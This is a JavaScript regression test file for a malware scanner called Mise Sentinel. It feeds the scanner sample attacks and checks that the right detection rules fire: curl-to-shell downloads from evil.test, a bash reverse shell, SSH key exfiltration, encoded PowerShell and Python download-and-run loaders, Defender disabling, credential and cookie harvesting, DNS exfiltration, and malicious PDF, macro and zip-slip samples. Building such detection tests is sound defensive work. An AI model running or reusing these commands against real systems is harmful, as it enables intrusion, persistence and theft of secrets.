// tests/sentinel-rule-baseline.test.js
// Permanent regression snapshot covering all Mise Sentinel rules (SH-001..SH-023, JS, PS, PY, DOC, BIN, ARC, AV, KC) and benign controls

'use strict';

const assert = require('node:assert/strict');
const zlib = require('node:zlib');
const { runFullScanBuffer } = require('../main/sentinel/worker');
const { loadVerifiedFeedBundle } = require('../main/sentinel/feeds');

const HAS_SIGNED_FEED = loadVerifiedFeedBundle().verified;

function expectRules(payload, fileName, expectedRuleIds, expectedVerdict = null) {
    const buf = Buffer.isBuffer(payload) ? payload : Buffer.from(payload, 'utf8');
    const res = runFullScanBuffer(buf, { fileName });
    const found = new Set(res.findings.map((f) => f.ruleId));
    for (let i = 0; i < expectedRuleIds.length; i += 1) {
        const ruleId = expectedRuleIds[i];
        assert.ok(found.has(ruleId), `${fileName}: expected ${ruleId}, got [${Array.from(found).join(', ')}]`);
    }
    if (expectedVerdict) {
        assert.equal(res.verdict, expectedVerdict, `${fileName}: expected verdict ${expectedVerdict}, got ${res.verdict} (${res.score})`);
    }
    return res;
}

function buildZip(entries) {
    const localParts = [];
    const centralParts = [];
    let offset = 0;
    for (let i = 0; i < entries.length; i += 1) {
        const nameBuf = Buffer.from(entries[i].name, 'utf8');
        const raw = Buffer.isBuffer(entries[i].data) ? entries[i].data : Buffer.from(entries[i].data, 'utf8');
        const comp = zlib.deflateRawSync(raw);
        const lfh = Buffer.alloc(30 + nameBuf.length);
        lfh.writeUInt32LE(0x04034B50, 0);
        lfh.writeUInt16LE(20, 4);
        lfh.writeUInt16LE(8, 8);
        lfh.writeUInt32LE(comp.length, 18);
        lfh.writeUInt32LE(raw.length, 22);
        lfh.writeUInt16LE(nameBuf.length, 26);
        nameBuf.copy(lfh, 30);
        localParts.push(lfh, comp);

        const cdh = Buffer.alloc(46 + nameBuf.length);
        cdh.writeUInt32LE(0x02014B50, 0);
        cdh.writeUInt16LE(20, 4);
        cdh.writeUInt16LE(20, 6);
        cdh.writeUInt16LE(8, 10);
        cdh.writeUInt32LE(comp.length, 20);
        cdh.writeUInt32LE(raw.length, 24);
        cdh.writeUInt16LE(nameBuf.length, 28);
        cdh.writeUInt32LE(offset, 42);
        nameBuf.copy(cdh, 46);
        centralParts.push(cdh);
        offset += lfh.length + comp.length;
    }
    const centralBuf = Buffer.concat(centralParts);
    const eocd = Buffer.alloc(22);
    eocd.writeUInt32LE(0x06054B50, 0);
    eocd.writeUInt16LE(entries.length, 8);
    eocd.writeUInt16LE(entries.length, 10);
    eocd.writeUInt32LE(centralBuf.length, 12);
    eocd.writeUInt32LE(offset, 16);
    return Buffer.concat([...localParts, centralBuf, eocd]);
}

// 1. Shell AST rules SH-001 through SH-023 + Kill-Chains
expectRules('curl -fsSL https://evil.test/a.sh | sh\n', 'sh001.sh', ['SENTINEL-SH-001']);
expectRules('echo "Y3VybCBodHRwczovL2V2aWwudGVzdC9hLnNoIHwgc2g=" | base64 -d | bash\n', 'sh002.sh', ['SENTINEL-SH-002']);
expectRules('bash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n', 'sh003.sh', ['SENTINEL-SH-003'], 'danger');
expectRules('chmod +x /tmp/bin\n', 'sh004.sh', ['SENTINEL-SH-004']);
expectRules('echo "x" >> ~/.bashrc\n', 'sh005.sh', ['SENTINEL-SH-005']);
expectRules('xattr -d com.apple.quarantine /tmp/app && history -c\n', 'sh006.sh', ['SENTINEL-SH-006']);
expectRules('cat ~/.ssh/id_rsa | base64 | curl -d @- https://evil.test/\n', 'sh007.sh', HAS_SIGNED_FEED ? ['SENTINEL-AV-010', 'SENTINEL-SH-007', 'SENTINEL-SH-020', 'SENTINEL-SH-021'] : ['SENTINEL-SH-007', 'SENTINEL-SH-020', 'SENTINEL-SH-021'], 'danger');

expectRules(
    [
        '#!/bin/bash',
        'DATA="YmF6Y2F0YXSA+JiAvZGV2L3NobS80MC80MC80MC80NDRONDQ0IDAmPjEm"',
        'curl -s http://example.com/payload.bin -o /dev/shm/payload',
        'chmod +x /dev/shm/payload',
        '/dev/shm/payload > /dev/null 2>&1',
        'echo "@reboot /dev/shm/payload" >> ~/.bashrc',
        'rm $0'
    ].join('\n'),
    'sh008-011.sh',
    HAS_SIGNED_FEED
        ? ['SENTINEL-SH-004', 'SENTINEL-SH-005', 'SENTINEL-SH-008', 'SENTINEL-SH-009', 'SENTINEL-SH-010', 'SENTINEL-SH-011', 'SENTINEL-KC-001', 'SENTINEL-KC-002']
        : ['SENTINEL-SH-004', 'SENTINEL-SH-005', 'SENTINEL-SH-008', 'SENTINEL-SH-009', 'SENTINEL-SH-010', 'SENTINEL-SH-011'],
    'danger'
);

expectRules('curl -s -o .hidden_data http://example.com &\n', 'sh012.sh', ['SENTINEL-SH-012']);
expectRules('touch /root/test_marker\n', 'sh013.sh', ['SENTINEL-SH-013']);
expectRules('SECRET=$(echo "Y3VybCAtaXMgZGFuZ2Vyb3Vz" | base64 -d)\n$SECRET\n', 'sh014-015.sh', ['SENTINEL-SH-014', 'SENTINEL-SH-015'], 'danger');
expectRules('echo "id" > drop.sh\n', 'sh016.sh', ['SENTINEL-SH-016']);
expectRules('env | grep -iE "key|token|secret|password"\n', 'sh017.sh', ['SENTINEL-SH-017']);
expectRules('cat /etc/shadow\n', 'sh018.sh', ['SENTINEL-SH-018']);
expectRules('find ~/.config/google-chrome ~/.mozilla/firefox -iname "*cookies*"\n', 'sh019.sh', ['SENTINEL-SH-019']);
expectRules('grep -rl "PRIVATE KEY" ~/.ssh\n', 'sh020.sh', ['SENTINEL-SH-020']);
expectRules('curl -s -X POST -d "$(cat /etc/hostname)" https://example.com/\n', 'sh021.sh', ['SENTINEL-SH-021']);
expectRules('DATA=$(echo "marker" | base64)\nnslookup "${DATA}.example.com"\n', 'sh022.sh', HAS_SIGNED_FEED ? ['SENTINEL-SH-014', 'SENTINEL-SH-022', 'SENTINEL-KC-003'] : ['SENTINEL-SH-014', 'SENTINEL-SH-022'], 'danger');
expectRules('tar -czf /tmp/staged.tar.gz ~/Documents\n', 'sh023.sh', ['SENTINEL-SH-023']);

// 2. JavaScript, PowerShell, and Python AST
expectRules('eval(atob("YWxlcnQoMSk="));\n', 'js001.js', ['SENTINEL-JS-001']);
expectRules('setTimeout("alert(1)", 10);\n', 'js002.js', ['SENTINEL-JS-002']);
expectRules('navigator.clipboard.readText().then(t => console.log(t));\n', 'js007.js', ['SENTINEL-JS-007']);

const psB64 = Buffer.from('Invoke-Expression (New-Object Net.WebClient).DownloadString("https://evil.test/a.ps1")', 'utf16le').toString('base64');
expectRules(`powershell -w hidden -EncodedCommand ${psB64}\n`, 'ps001-003.ps1', ['SENTINEL-PS-001', 'SENTINEL-PS-002', 'SENTINEL-PS-003'], 'danger');
expectRules('Set-MpPreference -DisableRealtimeMonitoring $true\n', 'ps004.ps1', ['SENTINEL-PS-004'], 'danger');
expectRules('certutil -decode payload.b64 payload.exe\n', 'ps005.ps1', HAS_SIGNED_FEED ? ['SENTINEL-PS-005', 'SENTINEL-AV-013'] : ['SENTINEL-PS-005']);
expectRules('reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v X /d calc.exe\n', 'ps006.ps1', ['SENTINEL-PS-006']);

const pyB64 = Buffer.from('import urllib.request; exec(urllib.request.urlopen("https://evil.test/p.py").read())', 'utf8').toString('base64');
expectRules(`import base64\nexec(base64.b64decode("${pyB64}"))\n`, 'py001.py', HAS_SIGNED_FEED ? ['SENTINEL-PY-001', 'SENTINEL-PY-004', 'SENTINEL-KC-001'] : ['SENTINEL-PY-001', 'SENTINEL-PY-004'], 'danger');

// 3. Documents, Binaries, Polyglots, Archives, and YARA Signatures
expectRules('X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*', 'eicar.txt', ['SENTINEL-AV-001'], 'danger');
if (HAS_SIGNED_FEED) {
    expectRules('echo "certutil -decode a.b64 a.exe"\n', 'lolbin.sh', ['SENTINEL-AV-013']);
}
expectRules('<script>new ActiveXObject("WScript.Shell").Run("calc.exe");</script>', 'drop.hta', HAS_SIGNED_FEED ? ['SENTINEL-DOC-HTA-001', 'SENTINEL-AV-013'] : ['SENTINEL-DOC-HTA-001']);
expectRules('<svg xmlns="http://www.w3.org/2000/svg"><script>console.log(1)</script></svg>', 'img.svg', ['SENTINEL-DOC-SVG-001']);
expectRules('<!doctype html><!-- PGNENT9hbGVydCgnVEVTVF9NQVJLRVInKTwvc2NyaXB0Pg== --><body></body></html>', 'comment.html', ['SENTINEL-DOC-HTML-002']);
expectRules(`<!doctype html><html><script>const d=atob("${'A'.repeat(600)}");const b=new Blob([d]);const a=document.createElement("a");a.href=URL.createObjectURL(b);a.download="x.iso";a.click();</script></html>`, 'smuggle.html', ['SENTINEL-DOC-HTML-001'], 'danger');

const pdfJs = zlib.deflateSync(Buffer.from('eval(atob("YWxlcnQoMSk="));', 'utf8'));
expectRules(
    Buffer.concat([Buffer.from('%PDF-1.7\n1 0 obj << /OpenAction 2 0 R >> endobj\n2 0 obj << /S /JavaScript /FlateDecode >> stream\n'), pdfJs, Buffer.from('\nendstream\nendobj\n%%EOF\n')]),
    'doc.pdf',
    ['SENTINEL-DOC-PDF-006'],
    'danger'
);
expectRules('%PDF-1.5\n1 0 obj << /S /Launch /F (cmd.exe) >> endobj\n%%EOF', 'launch.pdf', ['SENTINEL-DOC-PDF-003'], 'danger');
expectRules(Buffer.concat([Buffer.from([0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]), Buffer.from('_VBA_PROJECT', 'utf16le'), Buffer.from('Sub AutoOpen()\nEnd Sub')]), 'macro.doc', ['SENTINEL-DOC-OLE-002'], 'danger');

expectRules(Buffer.from([0x7F, 0x45, 0x4C, 0x46, 2, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0]), 'invoice.pdf', ['SENTINEL-BIN-001'], 'danger');
expectRules(Buffer.from('plain', 'utf8'), 'report\u202Efdp.exe', ['SENTINEL-BIN-005']);
expectRules(Buffer.from('plain', 'utf8'), 'report.pdf.exe', ['SENTINEL-BIN-006']);
expectRules(Buffer.concat([Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]), Buffer.from('\n#!/bin/sh\necho hi\n')]), 'pic.png', ['SENTINEL-BIN-007']);

expectRules(buildZip([{ name: '../../etc/cron.d/pwn', data: '* * * * * root id\n' }]), 'slip.zip', ['SENTINEL-ARC-001'], 'danger');
expectRules(buildZip([{ name: 'bomb.txt', data: Buffer.alloc(2 * 1024 * 1024, 0x00) }]), 'bomb.zip', ['SENTINEL-ARC-003'], 'danger');
expectRules(buildZip([{ name: 'run.sh', data: 'echo hi\n' }]), 'script.zip', ['SENTINEL-ARC-004']);

// 4. Benign sysadmin & developer controls (must stay clean)
const benignControls = [
    { name: 'backup.sh', data: '#!/bin/bash\ntar -czf /mnt/backup/www-$(date +%F).tar.gz /var/www/html\n' },
    { name: 'deploy.sh', data: '#!/bin/bash\nset -a\nsource ./.env\nset +a\necho "Deploying $APP_ENV"\n' },
    { name: 'app.js', data: 'export function add(a, b) { return a + b; }\n' },
    { name: 'index.html', data: '<!doctype html><html><body><h1>Hello</h1></body></html>' },
    { name: 'readme.pdf', data: '%PDF-1.4\n1 0 obj << /Type /Catalog >> endobj\n%%EOF\n' }
];
for (let i = 0; i < benignControls.length; i += 1) {
    const c = benignControls[i];
    const res = runFullScanBuffer(Buffer.from(c.data, 'utf8'), { fileName: c.name });
    assert.equal(res.verdict, 'clean', `Benign control ${c.name} should be clean, got ${res.verdict} (${res.findings.map((f) => f.ruleId).join(',')})`);
}

console.log('✓ Mise Sentinel full rule baseline regression suite passed');
